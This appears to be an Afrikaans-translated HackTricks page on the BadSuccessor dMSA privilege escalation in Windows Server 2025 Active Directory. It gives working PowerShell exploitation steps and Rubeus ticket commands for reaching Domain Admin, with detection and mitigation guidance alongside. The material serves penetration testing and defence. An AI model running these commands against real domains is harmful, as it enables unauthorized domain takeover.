# <span class="translation-source-anchor" id="badsuccessor-privilege-escalation-via-delegated-msa-migration-abuse"></span>BadSuccessor: Voorregte-eskalasie via misbruik van gedelegeerde MSA-migrasie

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Oorsig

Gedelegeerde Bestuurde Diensrekeninge (**dMSA**) is die volgende generasie-opvolger van **gMSA** wat saam met Windows Server 2025 bekendgestel word.  ’n Geldige migrasiewerkvloei stel administrateurs in staat om ’n *ou* rekening (gebruiker-, rekenaar- of diensrekening) met ’n dMSA te vervang terwyl toestemmings deursigtig behoue bly.  Die werkvloei is beskikbaar via PowerShell-cmdlets soos `Start-ADServiceAccountMigration` en `Complete-ADServiceAccountMigration` en maak staat op twee LDAP-kenmerke van die **dMSA-objek**:

* **`msDS-ManagedAccountPrecededByLink`** – *DN-skakel* na die vervangde (ou) rekening.
* **`msDS-DelegatedMSAState`**       – migrasietoestand (`0` = geen, `1` = aan die gang, `2` = *voltooi*).<sup>[[1]](#references)</sup>

As ’n aanvaller **enige** dMSA binne ’n OU kan skep en dié 2 kenmerke direk kan manipuleer, sal LSASS en die KDC die dMSA as ’n *opvolger* van die gekoppelde rekening behandel.  Wanneer die aanvaller vervolgens as die dMSA staaf, **erf hulle al die voorregte van die gekoppelde rekening** – tot by **Domeinadministrateur** indien die Administrateur-rekening gekoppel is.<sup>[[1]](#references)</sup>

Unit 42 het hierdie tegniek in 2025 **BadSuccessor** gedoop. Microsoft het dit later **CVE-2025-53779** toegeken en in **Augustus 2025** ’n sekuriteitsopdatering vrygestel. Die tegniek is steeds relevant vir omgewings met ongepatchte Windows Server 2025 en vir hersiening van gevaarlike OU-delegering.<sup>[[1]](#references)[[2]](#references)[[6]](#references)</sup>

Op gepatchte DC’s kan ’n [tweesydige dMSA-migrasie](acl-persistence-abuse/BadSuccessor.md#bettersuccessor-after-the-kdc-patch) steeds ’n teikenrekening blootstel wanneer die aanvaller ook die migrasiekenmerke daarvan kan skryf. Dit is ’n enger aanval as die oorspronklike aanval op enige teiken.

### <span class="translation-source-anchor" id="attack-prerequisites"></span>Aanvalvoorvereistes

1. ’n Rekening wat *toegelaat word* om voorwerpe binne **’n organisatoriese eenheid (OU)** te skep *en* ten minste een van die volgende het:
   * `Create Child` → **`msDS-DelegatedManagedServiceAccount`** -objekklas
   * `Create Child` → **`All Objects`** (algemene skepping)
2. Netwerkverbinding met LDAP en Kerberos (standaardscenario met domeinaansluiting / afstandsaanval).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="enumerating-vulnerable-ous"></span>Opsporing van kwesbare OU’s

Unit 42 het ’n PowerShell-helper-skrip vrygestel wat die sekuriteitsbeskrywers van elke OU ontleed en die vereiste ACE’s uitlig:<sup>[[1]](#references)</sup>

```powershell
Get-BadSuccessorOUPermissions.ps1 -Domain contoso.local
```

Onder die kap voer die skrip ’n LDAP-soektog met bladsye vir `(objectClass=organizationalUnit)` uit en kontroleer elke `nTSecurityDescriptor` vir

* `ADS_RIGHT_DS_CREATE_CHILD` (0x0001)
* `Active Directory Schema ID: 31ed51fa-77b1-4175-884a-5c6f3f6f34e8` (objekklas *msDS-DelegatedManagedServiceAccount*)

## <span class="translation-source-anchor" id="exploitation-steps"></span>Uitbuitingstappe

Sodra ’n skryfbare OU geïdentifiseer is, is die aanval slegs 3 LDAP-skryfbewerkings ver:<sup>[[1]](#references)</sup>

```powershell
# 1. Create a new delegated MSA inside the delegated OU
New-ADServiceAccount -Name attacker_dMSA \
                     -DNSHostName host.contoso.local \
                     -Path "OU=DelegatedOU,DC=contoso,DC=com"

# 2. Point the dMSA to the target account (e.g. Domain Admin)
Set-ADServiceAccount attacker_dMSA -Add \
    @{msDS-ManagedAccountPrecededByLink="CN=Administrator,CN=Users,DC=contoso,DC=com"}

# 3. Mark the migration as *completed*
Set-ADServiceAccount attacker_dMSA -Replace @{msDS-DelegatedMSAState=2}
```

Ná replikasie kan die aanvaller eenvoudig as `attacker_dMSA$` **aanmeld** of ’n Kerberos-TGT aanvra – Windows sal die token van die *vervange* rekening saamstel.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="automation"></span>Outomatisering

Verskeie openbare PoC’s omvat die hele werkvloei, insluitend wagwoordherwinning en kaartjiebestuur:

* SharpSuccessor (C#) – [https://github.com/logangoins/SharpSuccessor](https://github.com/logangoins/SharpSuccessor)<sup>[[3]](#references)</sup>
* BadSuccessor.ps1 (PowerShell) – [https://github.com/LuemmelSec/Pentest-Tools-Collection/blob/main/tools/ActiveDirectory/BadSuccessor.ps1](https://github.com/LuemmelSec/Pentest-Tools-Collection/blob/main/tools/ActiveDirectory/BadSuccessor.ps1)<sup>[[4]](#references)</sup>
* NetExec-module – `badsuccessor` (Python) – [https://github.com/Pennyw0rth/NetExec](https://github.com/Pennyw0rth/NetExec)<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="post-exploitation"></span>Na-uitbuiting

```powershell
# Request a TGT for the dMSA and inject it (Rubeus)
Rubeus asktgt /user:attacker_dMSA$ /password:<ClearTextPwd> /domain:contoso.local
Rubeus ptt /ticket:<Base64TGT>

# Access Domain Admin resources
dir \\DC01\C$
```

## <span class="translation-source-anchor" id="detection--hunting"></span>Opsporing en jag

Skakel **objekouditering** op OU’s aan en monitor die volgende Windows-sekuriteitsgebeurtenisse:<sup>[[1]](#references)[[2]](#references)</sup>

* **5137** – Skep van die **dMSA** -objek
* **5136** – Wysiging van **`msDS-ManagedAccountPrecededByLink`**
* **4662** – Veranderinge aan spesifieke kenmerke
  * GUID `2f5c138a-bd38-4016-88b4-0ec87cbb4919` → `msDS-DelegatedMSAState`
  * GUID `a0945b2b-57a2-43bd-b327-4d112a4e8bd1` → `msDS-ManagedAccountPrecededByLink`
* **2946** – Uitreiking van TGT vir die dMSA

Deur `4662` (wysiging van kenmerk), `4741` (skepping van ’n rekenaar-/diensrekening) en `4624` (daaropvolgende aanmelding) met mekaar te korreleer, kan BadSuccessor-aktiwiteit vinnig uitgewys word. XDR-oplossings soos **XSIAM** sluit klaargemaakte navrae in (sien verwysings).<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="mitigation"></span>Versagting

* Pas Microsoft se sekuriteitsopdatering vir **CVE-2025-53779** toe en verifieer die pleistervlak van elke Windows Server 2025-domeinbeheerder.<sup>[[6]](#references)</sup>
* Pas die beginsel van **minste voorregte** toe – delegeer die bestuur van *diensrekeninge* slegs aan vertroude rolle.
* Verwyder `Create Child` / `msDS-DelegatedManagedServiceAccount` uit OU’s wat dit nie uitdruklik benodig nie.
* Monitor die gebeurtenis-ID’s hierbo en stel waarskuwings in wanneer *nie-Tier-0* -identiteite dMSA’s skep of wysig.

## <span class="translation-source-anchor" id="see-also"></span>Sien ook


{{#ref}}
golden-dmsa-gmsa.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [BadSuccessor: Misbruik van dMSA om voorregte in Active Directory te eskaleer – Akamai](https://www.akamai.com/blog/security-research/abusing-dmsa-for-privilege-escalation-in-active-directory)
- [2] [Unit42 – Wanneer goeie rekeninge sleg raak: Misbruik van gedelegeerde bestuurde diensrekeninge](https://unit42.paloaltonetworks.com/badsuccessor-attack-vector/)
- [3] [SharpSuccessor PoC](https://github.com/logangoins/SharpSuccessor)
- [4] [BadSuccessor.ps1 – Versameling van penetrasietoetsnutsgoed](https://github.com/LuemmelSec/Pentest-Tools-Collection/blob/main/tools/ActiveDirectory/BadSuccessor.ps1)
- [5] [NetExec BadSuccessor-module](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/badsuccessor.py)
- [6] [Microsoft-sekuriteitsreaksiesentrum – CVE-2025-53779](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-53779)

{{#include ../../banners/hacktricks-training.md}}
